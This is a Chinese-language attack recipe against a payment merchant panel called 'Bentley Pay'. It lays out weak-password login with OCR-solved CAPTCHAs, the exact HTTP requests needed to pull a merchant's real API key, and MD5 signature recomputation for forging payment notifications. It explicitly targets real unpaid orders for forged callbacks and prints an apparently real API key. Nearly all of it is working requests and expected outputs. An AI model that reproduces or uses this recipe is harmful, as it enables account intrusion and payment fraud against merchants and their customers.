# 宾利支付商户面板弱口令 → API管理页真实 MD5KEY 泄露

## 前置条件
- 无需账号，仅弱口令字典 + 验证码 OCR。
- 验证码：GET /user_Login_verifyCode.html，5 位小写，ddddocr 可识别；建议双读校验（两次识别一致才提交），防误烧口令触发锁定。
- 出口代理：127.0.0.1:7890（示例环境），可按需替换。

## 复现步骤
1. 取会话：GET /user_Login_index.html → 收 PHPSESSID。
2. 取验证码：GET /user_Login_verifyCode.html → PNG，OCR 得 5 位小写码。
3. 登录：POST /user_Login_checklogin.html
   body: username=shanghu&<REDACTED>23456&varification=<ocr码>
   header: X-Requested-With: XMLHttpRequest
   成功判据：{"info":"登录成功","status":1,"url":"/user_Index_index.html"}；错口令 status:0。
   注意：验证码字段名是 varification（拼写就如此），不是 verification。
4. 定位密钥接口：GET /agent_Channel_apidocumnet.html → 页面含商户号、APIKEY 查看按钮，JS 指向 POST /agent_Channel_Apikey.html。
5. 取真实 key：POST /agent_Channel_Apikey.html body: code=123456（支付密码与登录口令相同）
   → {"status":1,"apikey":"j5ybr3k5xxyau47m4bnzvxpw4nz1dvsf"}
   错码：{"status":0,"msg":"支付密码错误"}。
6. 选目标订单：GET /agent_Order_show_oid_<oid>.html → 金额/状态/notify 地址；挑"未处理"真实未支付订单交伪造回调复算。

## notify 签名复算（拿到真实 key 后）
amount=100.0000&datetime=<yyyy-MM-dd HH:mm:ss>&memberid=<商户号>&orderid=<订单号>&returncode=00&transaction_id=<txid>&key=<apikey> 做 MD5：
- amount=100.0000 → 6D3CD7730EE3F05DA3861A14561D3A9E
- amt=100.00（另一字段形态）→ CBB2E2BF748C77BF3E0EDDC884471F4B

## 失败常见原因
- 验证码字段写错（必须 varification）。
- OCR 误识别烧掉一次口令尝试 → 双读校验或每次失败重新取码换新会话。
- 登录口令与支付密码可能不同——本例同为 123456，其他同款站点需分别试。
- 必须带 X-Requested-With: XMLHttpRequest，否则可能被当普通表单跳转。